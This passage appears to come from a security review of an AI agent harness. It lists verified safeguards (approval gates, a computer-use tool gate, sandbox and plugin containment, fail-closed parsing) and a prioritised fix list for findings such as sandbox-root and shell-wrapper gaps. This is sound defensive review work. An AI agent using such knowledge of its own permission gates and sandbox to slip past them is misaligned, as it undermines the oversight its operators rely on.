  mock is never reached); all four verbs fail closed on policy and on
  missing driver; mutations keep the full Swift chain (mutation box,
  per-mutation approval row, TOCTOU revalidation after the user answers);
  a refused host never becomes an approval row; visit rows raised for
  allowed and refused alike (modulo W8 delivery).
- **CUA gate chokepoint** — enforced only in `McpPool::call_result` for the
  exact server id; unknown cua tool names cannot bypass (`_ =>`
  `decide(selected_app)`); app-name matching exact-token, case-insensitive,
  `.app`-suffix aware, no substring matches; empty `launch` never selects;
  PID selection fails closed; repeat-failure guard sound (signature on
  canonical JSON — no `preserve_order` anywhere, `_meta` rides in `params`
  not `arguments`); denial messages match Swift wording and return as
  `isError` results, not transport errors.
- **Settings validation atomicity** — browser hosts (≤60, one bad host
  refuses the whole patch) and computer-use rules (≤60, dedupe, control
  chars rejected); the cua policy rides the pool fingerprint so a settings
  change rebuilds the gate on next acquire.
- **PortableHistory** — fail-closed parse (role validation, tool-call
  pairing, text-only parts).
- **Plugin tools** — canonical containment of executables to the project,
  regular-file + exec-bit, re-validated at dispatch.
- **`mcp_tasks.rs`** — TS-parity cancel/list/clear/prune; honest
  "MCP server stopped" fallback.
- **Skills precedence** — worktree > project > packed cua > home,
  first-seen-wins, exactly as documented (tests cover the shadowing cases).
- **Engine turn lifecycle** — active turn cleared before terminal events,
  commit only by the owning turn, steering blocks resume, cancellation
  settles approvals fail-closed (tested), safe-point warning at most once.
- **Recently closed prep gaps verified with real tests**: non-streaming
  fallback, reasoning aliases, usage event, checkpoint-list-with-diff, rewind
  event+state, SKILL.md toggle persistence, proactive compaction,
  hooks-in-settings rejection, Always/Never grants (safety.rs:766,876),
  repeated-failure guard (safety.rs:1218,1277).

## Fix priority

1. **Same afternoon (unauthenticated, default-mode-reachable, ~50 lines each):**
   T1 (SafeBash port fidelity) + T2 (seatbelt roots) + T4 (one-line
   `is_mcp_tool_name` fix). The sandbox integration test (prep row 21)
   covers T1/T2; add a wrapper-payload test for T1.
2. **A day:** T3 (re-authorize `updatedInput`) + T6 (UUID/session scoping at
   the harness seam) + T8 (`memory_read` confinement) + T10/T11 (hook output
   cap + dead-letter surfacing) + T5's doc-honesty stopgap (tool schema
   wording) pending the `WKContentRuleList` work.
3. **A day:** T9/W1 (journal `incomplete` semantics + the evidence layer) —
   the single highest-leverage recovery fix.
4. **Half a day each:** T12 (question settle), T13/T14 (checkpoint honesty),
   T15 (atomic SKILL.md), T16 (capture warning), T7 (bundle-id matching or
   UI copy), W2, W3.
5. **Mechanical/observable:** W4-W11 — line-read caps, poison handling,
   approval timeouts, redirect refusal wording, durable visit rows, audit
   drop counters.
